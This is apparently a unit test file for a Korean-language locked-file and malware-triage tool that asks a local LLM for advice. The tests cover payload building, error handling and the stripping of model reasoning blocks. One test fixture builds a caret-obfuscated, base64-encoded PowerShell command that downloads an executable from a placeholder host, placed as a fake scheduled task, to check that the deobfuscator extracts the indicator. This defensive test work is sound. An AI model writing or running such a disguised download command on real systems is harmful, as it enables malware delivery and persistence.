"""Unit tests for optional local LLM locked-file advisor."""

from __future__ import annotations

import json
import unittest
import urllib.error
from unittest.mock import MagicMock, patch

from locked_file_manager import (
    build_locked_file_llm_payload,
    query_locked_file_ai_summary,
)
from locked_file_manager.ai_context import (
    deobfuscate_command_snippet,
    extract_triage_metadata,
    summarize_history_deltas,
)


class LockedFileAiAdvisorTests(unittest.TestCase):
    def test_returns_notice_without_network_when_unconfigured(self) -> None:
        with patch(
            "locked_file_manager.ai_advisor.urllib.request.urlopen"
        ) as m:
            out = query_locked_file_ai_summary({}, {}, "", "")
        m.assert_not_called()
        self.assertIn("설정 · AI", out)

    def test_queries_openai_compatible_endpoint_and_parses_response(
        self,
    ) -> None:
        diag = {
            "path": r"C:\Users\u\OneDrive\bad.exe",
            "exists": True,
            "sha256": "a" * 64,
            "causes": ["다른 프로그램이 사용 중"],
            "locking_processes": [{"pid": 100, "app_name": "OneDrive.exe"}],
        }
        trace = {
            "scan_status": "complete",
            "cloud_sync_hint": "OneDrive 동기화 폴더",
            "clues": [{"source": "cloud_sync", "location": "OneDrive"}],
            "errors": [],
        }
        payload = build_locked_file_llm_payload(diag, trace)
        self.assertEqual(payload["cloud_sync_hint"], "OneDrive 동기화 폴더")

        fake_resp = MagicMock()
        fake_resp.read.return_value = json.dumps(
            {"choices": [{"message": {"content": "1) OneDrive 동기화 중단"}}]}
        ).encode("utf-8")
        fake_resp.__enter__.return_value = fake_resp

        with patch(
            "locked_file_manager.ai_advisor.urllib.request.urlopen",
            return_value=fake_resp,
        ) as mock_open:
            out = query_locked_file_ai_summary(
                diag, trace, "http://127.0.0.1:11434/v1", "qwen", lang="ko"
            )

        self.assertIn("OneDrive 동기화 중단", out)
        req = mock_open.call_args[0][0]
        sent = json.loads(req.data.decode("utf-8"))
        self.assertIn("한국어로만", sent["messages"][0]["content"])

    def test_handles_connection_and_parse_errors_safely(self) -> None:
        with patch(
            "locked_file_manager.ai_advisor.urllib.request.urlopen",
            side_effect=urllib.error.URLError("offline"),
        ):
            err_net = query_locked_file_ai_summary(
                {}, {}, "http://127.0.0.1:11434/v1", "qwen"
            )
        self.assertIn("LLM 연결 실패", err_net)

        bad_resp = MagicMock()
        bad_resp.read.return_value = b"{not-json"
        bad_resp.__enter__.return_value = bad_resp
        with patch(
            "locked_file_manager.ai_advisor.urllib.request.urlopen",
            return_value=bad_resp,
        ):
            err_parse = query_locked_file_ai_summary(
                {}, {}, "http://127.0.0.1:11434/v1", "qwen"
            )
        self.assertIn("LLM 응답 파싱 실패", err_parse)

    def test_deobfuscates_caret_and_base64_and_builds_deltas(
        self,
    ) -> None:
        import base64

        cmd = "Invoke-WebRequest https://example.invalid/x.exe"
        b64 = base64.b64encode(cmd.encode("utf-16le")).decode("ascii")
        snippet = deobfuscate_command_snippet(
            f"p^o^wershell.exe -EncodedCommand {b64}"
        )
        self.assertIn("powershell.exe", snippet["caret_cleaned"])
        self.assertIn("https://example.invalid/x.exe", snippet["indicators"])

        clues = [
            {
                "source": "scheduled_task",
                "location": "\\Updater",
                "detail": f"powershell.exe -EncodedCommand {b64}",
            }
        ]
        history = [
            {
                "timestamp": "2026-12-19 19:10:00",
                "action": "quarantine",
                "status": "quarantined",
                "path": "C:\\Users\\u\\AppData\\Local\\Temp\\x.exe",
            },
            {
                "timestamp": "2026-12-19 19:00:00",
                "action": "delete",
                "status": "failed",
                "path": "C:\\Users\\u\\AppData\\Local\\Temp\\x.exe",
            },
        ]
        deltas = summarize_history_deltas(
            history, "C:\\Users\\u\\AppData\\Local\\Temp\\x.exe"
        )
        self.assertEqual(deltas["intervals_seconds"], [600])

        meta = extract_triage_metadata(
            "C:\\Users\\u\\AppData\\Local\\Temp\\x.exe",
            {"packer": {"likely_packed": True, "packer": "UPX"}},
        )
        self.assertIn("AppData/Temp", meta["location_class"])
        self.assertTrue(meta["likely_packed"])

        payload = build_locked_file_llm_payload(
            {"path": "C:\\Users\\u\\AppData\\Local\\Temp\\x.exe"},
            {"scan_status": "complete", "clues": clues, "errors": []},
            history=history,
            triage_report={"packer": {"likely_packed": True, "packer": "UPX"}},
        )
        self.assertEqual(len(payload["deobfuscated_clues"]), 1)
        self.assertEqual(
            payload["history_delta_summary"]["intervals_seconds"], [600]
        )


class LocalTriageLlmReasoningFilterTests(unittest.TestCase):
    def test_strips_to_self_and_harmony_and_think_blocks(self) -> None:
        from local_triage import (
            LLM_OUTPUT_LANGUAGE_INSTRUCTIONS,
            _extract_streaming_visible_text,
            strip_llm_reasoning,
        )

        raw_to_self = (
            "to=selfWe need to respond in Korean only.\n"
            "Lots of internal English reasoning...\n"
            "assistant to=user**1. 파일 성격 요약**\n- 정상 스크립트"
        )
        self.assertEqual(
            strip_llm_reasoning(raw_to_self),
            "**1. 파일 성격 요약**\n- 정상 스크립트",
        )

        raw_harmony = (
            "<|channel|>analysis<|message|>internal thought<|end|>"
            "<|start|>assistant<|channel|>final<|message|>최종 보고서<|return|>"
        )
        self.assertEqual(strip_llm_reasoning(raw_harmony), "최종 보고서")

        raw_think = "<think>hidden reasoning</think>\n\n1. 요약 본문"
        self.assertEqual(strip_llm_reasoning(raw_think), "1. 요약 본문")

        # Streaming hides incomplete reasoning until final marker arrives
        self.assertEqual(_extract_streaming_visible_text("to=selfthinking..."), "")
        self.assertEqual(_extract_streaming_visible_text("<think>abc"), "")
        self.assertEqual(
            _extract_streaming_visible_text("to=selfabcassistant to=user최종"),
            "최종",
        )

        ko_inst = LLM_OUTPUT_LANGUAGE_INSTRUCTIONS["ko"]
        self.assertIn("SHA-256", ko_inst)
        self.assertIn("추론", ko_inst)

    def test_query_local_llm_streaming_filters_reasoning(self) -> None:
        from local_triage import query_local_llm

        sse_lines = [
            b'data: {"choices":[{"delta":{"content":"to=selfinternal "}}]}\n',
            b'data: {"choices":[{"delta":{"content":"reasoning..."}}]}\n',
            b'data: {"choices":[{"delta":{"content":"assistant to=user**1. '
            b'\xec\x9a\x94\xec\x95\xbd**"}}]}\n',
            b'data: {"choices":[{"delta":{"content":"\\n- \xec\xa0\x95\xec\x83\x81"}}]}\n',
            b"data: [DONE]\n",
        ]
        fake_resp = MagicMock()
        fake_resp.headers = {"Content-Type": "text/event-stream"}
        fake_resp.__iter__.return_value = iter(sse_lines)
        fake_resp.__enter__.return_value = fake_resp

        streamed: list[str] = []
        with patch(
            "local_triage.urllib.request.urlopen",
            return_value=fake_resp,
        ):
            out = query_local_llm(
                {"target": {"path": "x.py"}},
                base_url="http://127.0.0.1:8000/v1",
                model="test-model",
                on_chunk=streamed.append,
            )

        self.assertEqual(out, "**1. 요약**\n- 정상")
        self.assertEqual("".join(streamed), "**1. 요약**\n- 정상")

    def test_query_local_llm_retries_compact_on_http_400_and_reports_detail(self) -> None:
        import io
        import urllib.error
        from local_triage import query_local_llm

        http_400 = urllib.error.HTTPError(
            url="http://127.0.0.1:8038/v1/chat/completions",
            code=400,
            msg="Bad Request",
            hdrs=None,  # type: ignore[arg-type]
            fp=io.BytesIO(b'{"error":{"message":"maximum context length exceeded"}}'),
        )
        ok_resp = MagicMock()
        ok_resp.headers = {"Content-Type": "application/json"}
        ok_resp.read.return_value = json.dumps(
            {"choices": [{"message": {"content": "축약 재시도 성공"}}]}
        ).encode("utf-8")
        ok_resp.__enter__.return_value = ok_resp

        with patch(
            "local_triage.urllib.request.urlopen",
            side_effect=[http_400, ok_resp],
        ) as mock_open:
            out = query_local_llm(
                {"file": "FreeCAD.exe", "symbols": {"risk_score": 0}},
                base_url="http://127.0.0.1:8038/v1",
                model="test-model",
                unlimited=True,
            )
        self.assertEqual(out, "축약 재시도 성공")
        self.assertEqual(mock_open.call_count, 2)

        http_400_a = urllib.error.HTTPError(
            url="http://127.0.0.1:8038/v1/chat/completions",
            code=400,
            msg="Bad Request",
            hdrs=None,  # type: ignore[arg-type]
            fp=io.BytesIO(b'{"error":{"message":"maximum context length exceeded"}}'),
        )
        http_400_b = urllib.error.HTTPError(
            url="http://127.0.0.1:8038/v1/chat/completions",
            code=400,
            msg="Bad Request",
            hdrs=None,  # type: ignore[arg-type]
            fp=io.BytesIO(b'{"error":{"message":"maximum context length exceeded"}}'),
        )
        with patch(
            "local_triage.urllib.request.urlopen",
            side_effect=[http_400_a, http_400_b],
        ):
            err_out = query_local_llm(
                {"file": "FreeCAD.exe"},
                base_url="http://127.0.0.1:8038/v1",
                model="test-model",
                unlimited=True,
            )
        self.assertIn("maximum context length exceeded", err_out)


if __name__ == "__main__":
    unittest.main()
